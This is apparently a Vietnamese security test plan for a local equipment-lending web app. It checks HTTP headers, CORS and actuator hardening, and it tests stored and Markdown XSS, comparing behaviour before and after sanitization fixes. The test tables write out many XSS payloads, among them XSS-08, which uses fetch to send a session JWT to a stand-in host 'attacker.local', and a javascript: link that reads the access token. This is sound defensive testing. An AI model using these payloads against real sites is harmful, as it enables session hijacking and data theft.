# TẬP HỢP TEST CASE KIỂM THỬ BẢO MẬT — TASK #3 (ISSUE #3)

**Dự án:** Thiết Bị 247 | **Nhánh:** `feat/thuong-xss-ui-report` | **Người thực hiện:** Nguyễn Thị Thương (`thuong614oh65`)  
**Base URL:** `http://localhost:8081/thietbi247` (Giao diện Web: `http://localhost:5173`)  
**Mục tiêu kiểm thử:**
- `TC-01` — Kiểm tra **HTTP Security Headers & Content-Security-Policy (CSP)** (`SecurityHeadersFilter.java`, `SecurityConfig.java`, `vite.config.mjs`)
- `TC-02` — Kiểm tra **CORS Preflight nghiêm ngặt** (`CorsConfig.java`, `SecurityConfig.java`)
- `TC-03` — Kiểm thử **Stored XSS** trên **Thiết bị & URL ảnh** (`DeviceService.java`, `DeviceList.jsx`, `AdminDevices.jsx`)
- `TC-04` — Kiểm thử **Stored XSS** trên **Báo cáo sự cố & Thông báo** (`ErrorReportService.java`, `ApprovalService.java`, `NotificationList.jsx`)
- `TC-05` — Kiểm thử **Markdown / DOM XSS** trên **ChatBot AI** (`ChatAIService.java`, `ChatBotWidget.jsx`, `DOMPurify`)
- `TC-06` — Kiểm tra **Hardening Cấu hình, Actuator & Không rò rỉ Stacktrace/SQL** (`application.yaml`, `GlobalExceptionHandler.java`)

---

## 0. Lấy JWT Token trên Postman (Chạy trước các API cần đăng nhập)

- **Method:** `POST`
- **URL:** `http://localhost:8081/thietbi247/api/auth/token`
- **Headers:** `Content-Type: application/json`
- **Body (`raw` -> `JSON`):**
```json
{
  "username": "admin",
  "password": "admin"
}
```
> Copy chuỗi `data.token` trả về để dán vào tab **Authorization -> Bearer Token** cho các request `TC-03`, `TC-04`.

---

## 1. TC-01 — Kiểm tra HTTP Security Headers & CSP (Không cần Token)

- **Method:** `GET`
- **URL:** `http://localhost:8081/thietbi247/api/admin/device`
- **Kiểm tra tab `Headers` của Response trả về trên Postman:**
  - `Content-Security-Policy` -> Phải có `default-src 'self'; script-src 'self'; frame-ancestors 'none'; object-src 'none'`
  - `X-Frame-Options` -> `DENY`
  - `X-Content-Type-Options` -> `nosniff`
  - `Referrer-Policy` -> `strict-origin-when-cross-origin`
  - `Permissions-Policy` -> `geolocation=(), microphone=(), camera=(), payment=(), usb=()`
  - `Cross-Origin-Resource-Policy` -> `same-site`
  - `Cache-Control` -> `no-store, no-cache, must-revalidate, max-age=0`

---

## 2. TC-02 — Kiểm tra CORS Preflight nghiêm ngặt (`OPTIONS`)

### Case TC-02-01: Gửi Header tùy biến lạ của kẻ tấn công (`X-Custom-Attacker-Header`)
- **Method:** `OPTIONS`
- **URL:** `http://localhost:8081/thietbi247/api/admin/device`
- **Headers:**
  - `Origin`: `http://localhost:5173`
  - `Access-Control-Request-Method`: `POST`
  - `Access-Control-Request-Headers`: `X-Custom-Attacker-Header`
- **Kỳ vọng:**
  - `[Before]`: `200 OK` (chấp nhận mọi header lạ vì `allowedHeaders("*")`).
  - `[After]`: `403 Forbidden` (chặn tuyệt đối).

### Case TC-02-02: Gửi từ Origin lạ giả mạo
- **Method:** `OPTIONS`
- **URL:** `http://localhost:8081/thietbi247/api/admin/device`
- **Headers:**
  - `Origin`: `https://evil-attacker.example`
  - `Access-Control-Request-Method`: `POST`
  - `Access-Control-Request-Headers`: `Authorization`
- **Kỳ vọng (`[After]`):** `403 Forbidden`.

### Case TC-02-03: Gửi từ đúng Origin Frontend & Header hợp lệ
- **Method:** `OPTIONS`
- **URL:** `http://localhost:8081/thietbi247/api/admin/device`
- **Headers:**
  - `Origin`: `http://localhost:5173`
  - `Access-Control-Request-Method`: `POST`
  - `Access-Control-Request-Headers`: `Authorization, Content-Type`
- **Kỳ vọng (`[After]`):** `200 OK`.

---

## 3. TC-03 — Stored XSS trên Thiết bị & Lược đồ URL ảnh (`Authorization: Bearer <TOKEN>`)

- **Bước chuẩn bị (Tạo 1 danh mục lấy `categoryId`):**
  - `POST http://localhost:8081/thietbi247/api/admin/category`
  - Body JSON:
    ```json
    { "category_name": "Thiết bị Lab Kiểm thử XSS" }
    ```

- **Method:** `POST`
- **URL:** `http://localhost:8081/thietbi247/api/admin/device`

### TC-03-01 (`XSS-10`): Tên thiết bị chứa `<img onerror>`, mô tả chứa `<script>`, ảnh chứa `JaVa\tScRiPt:`
```json
{
  "productName": "MacBook Pro M3 <img src=x onerror=alert('XSS_DEV')>",
  "quantity": 5,
  "status": "Sẵn sàng",
  "image": "JaVa\tScRiPt:alert('XSS_10_BYPASS')",
  "description": "Laptop đồ họa <script>alert('XSS_DESC')</script> hiệu năng cao",
  "categoryId": "<DIEN_CATEGORY_ID>"
}
```
- `[Before]`: `201 Created` — lưu nguyên `<img onerror=...>`, `<script>...</script>` và `JaVa\tScRiPt:...` vào DB.
- `[After]`: `201 Created` — `productName` còn `"MacBook Pro M3"`, `description` còn `"Laptop đồ họa hiệu năng cao"`, `image` bị tước thành `""`.

### TC-03-02 (`XSS-11`): Ảnh chứa `data:text/html;base64,...`
```json
{
  "productName": "Camera Hội nghị Logitech Rally",
  "quantity": 5,
  "status": "Sẵn sàng",
  "image": "data:text/html;base64,PHNjcmlwdD5hbGVydCgnWFNTXzExX0RBVEEnKTwvc2NyaXB0Pg==",
  "description": "Camera phòng họp trực tuyến 4K",
  "categoryId": "<DIEN_CATEGORY_ID>"
}
```
- `[Before]`: `201 Created` — lưu nguyên `data:text/html;base64,...` vào trường `image`.
- `[After]`: `201 Created` — `image` bị tước thành `""`, giao diện React hiển thị ảnh mặc định `/fallback-image.jpg`.

### TC-03-03 (`XSS-12-URL`): Ảnh dùng đường dẫn tương đối chéo miền `//evil.attacker.local/xss.svg`
```json
{
  "productName": "Bộ chuyển đổi HDMI Không dây",
  "quantity": 5,
  "status": "Sẵn sàng",
  "image": "//evil.attacker.local/xss.svg",
  "description": "Thiết bị trình chiếu không dây",
  "categoryId": "<DIEN_CATEGORY_ID>"
}
```
- `[After]`: `201 Created` — `image` bị chặn thành `""` (chống Open Redirect / nạp tài nguyên ngoài).

---

## 4. TC-04 — Ma trận XSS trên Báo cáo sự cố (`POST /api/admin/error_report`)

- **Bước chuẩn bị (Tạo & duyệt 1 phiếu mượn để lấy `requestBorrow_id`):**
  1. `POST http://localhost:8081/thietbi247/api/admin/request_borrow` -> lấy `data.id` (`<RB_ID>`).
  2. `GET http://localhost:8081/thietbi247/api/admin/approval/REQUEST_BORROW` -> lấy `id` (`<APPROVAL_ID>`).
  3. `PUT http://localhost:8081/thietbi247/api/admin/approval` với Body chứa XSS vào `reason`:
     ```json
     {
       "id": "<APPROVAL_ID>",
       "status": "APPROVED",
       "reason": "Đồng ý cấp thiết bị <script>alert('XSS_NOTI_SCRIPT')</script> chú ý bảo quản"
     }
     ```
     *(Kiểm tra lại tại `GET /api/admin/notification/myinfo`: bản `[Before]` hoặc chưa sanitize sẽ giữ nguyên chuỗi thô; bản `[After]` chỉ còn `"Phê duyệt mượn thiết bị: APPROVED - Lý do: Đồng ý cấp thiết bị chú ý bảo quản"`).*

- **URL test các payload XSS:** `POST http://localhost:8081/thietbi247/api/admin/error_report`
- **Thay giá trị `"description"` lần lượt bằng từng payload dưới đây:**

| Case ID | Payload JSON gửi trong `"description"` | Kỳ vọng `[Before]` | Kỳ vọng `[After]` |
| --- | --- | --- | --- |
| `XSS-01` | `"<script>alert('XSS_01_SCRIPT')</script>"` | `201 Created` (lưu bẩn DB) | `400 Bad Request` (`"Invalid message request"`) |
| `XSS-02` | `"Màn hình bị nhấp nháy <script>alert('XSS_02_STORED')</script>"` | `201 Created` (lưu cả `<script>`) | `201 Created` -> DB chỉ lưu `"Màn hình bị nhấp nháy"` |
| `XSS-03` | `"<img src=x onerror=\"alert('XSS_03_IMG_ONERROR')\">"` | `201 Created` (lưu bẩn DB) | `400 Bad Request` |
| `XSS-04` | `"<svg/onload=\"alert('XSS_04_SVG_ONLOAD')\">"` | `201 Created` (lưu bẩn DB) | `400 Bad Request` |
| `XSS-05` | `"<details open ontoggle=\"alert('XSS_05_DETAILS_ONTOGGLE')\">Chi tiết lỗi nguồn</details>"` | `201 Created` (lưu cả `<details ontoggle=...>`) | `201 Created` -> DB chỉ lưu `"Chi tiết lỗi nguồn"` |
| `XSS-06` | `"<iframe srcdoc=\"<script>alert('XSS_06_IFRAME_SRCDOC')</script>\"></iframe>"` | `201 Created` (lưu bẩn DB) | `400 Bad Request` |
| `XSS-07` | `"<a href=\"https://thietbi247.vn\" onmouseover=\"alert('XSS_07_MOUSEOVER')\">Di chuột xem mô tả lỗi</a>"` | `201 Created` (lưu cả `onmouseover=`) | `201 Created` -> DB chỉ lưu `"Di chuột xem mô tả lỗi"` |
| `XSS-08` | `"Lỗi cổng sạc <img src=x onerror=\"fetch('http://attacker.local/steal?jwt='+sessionStorage.getItem('accessToken'))\">"` | `201 Created` (lưu cả mã trộm JWT) | `201 Created` -> DB chỉ lưu `"Lỗi cổng sạc"` |
| `XSS-12` | `"<body onload=\"alert('XSS_12_BODY')\">Thiết bị hỏng cáp HDMI</body>"` | `201 Created` (lưu cả `<body onload=...>`) | `201 Created` -> DB chỉ lưu `"Thiết bị hỏng cáp HDMI"` |

---

## 5. TC-05 — ChatBot Markdown / DOM XSS (`POST /api/chat_AI` & Giao diện `ChatBotWidget.jsx`)

- **Method:** `POST`
- **URL:** `http://localhost:8081/thietbi247/api/chat_AI`
- **Body (`form-data` hoặc gõ thẳng vào khung Chat 🤖 trên Web `http://localhost:5173`):**

1. **Test 1 — Pure XSS `<img src=x onerror=...>`:**
   `message` = `<img src=x onerror="alert('XSS_03_IMG_ONERROR')">`
   - `[After]`: `400 Bad Request` (giao diện hiện thông báo từ chối an toàn, `0` alert).
2. **Test 2 — Câu hỏi trộn XSS `<img onerror>` + `<script>`:**
   `message` = `Tìm máy chiếu Epson <img src=x onerror="alert('XSS')"> <script>alert(1)</script>`
   - `[After]`: `200 OK` -> Backend lọc đầu vào còn `"Tìm máy chiếu Epson"`, đồng thời `renderSafeMarkdownToHtml` (`escapeHtml(true)`) + `DOMPurify` chặn 100% HTML nguy hiểm.
3. **Test 3 — Liên kết Markdown độc hại `XSS-09`:**
   `[Bấm vào đây để sửa lỗi](javascript:alert(sessionStorage.getItem('accessToken')))`
   - `[Before]`: Sinh `<a href="javascript:...">`, bấm vào là nổ alert lấy JWT.
   - `[After]`: `CommonMark sanitizeUrls(true)` + hook `DOMPurify` xóa thuộc tính `href`, chỉ còn `<a>Bấm vào đây để sửa lỗi</a>` vô hại.

---

## 6. TC-06 — Kiểm tra Actuator & Hardening Cấu hình

- **Method:** `GET`
- **URL:** `http://localhost:8081/thietbi247/actuator/health`
- **Kỳ vọng:**
  - `[Before]`: Chưa có rule `.denyAll()` trong `SecurityConfig.java`, log console in đầy SQL (`show-sql: true`).
  - `[After]`: Trả về `403 Forbidden` (ngay cả khi đính kèm JWT `ADMIN`), không in SQL, lỗi hệ thống không lộ stacktrace.
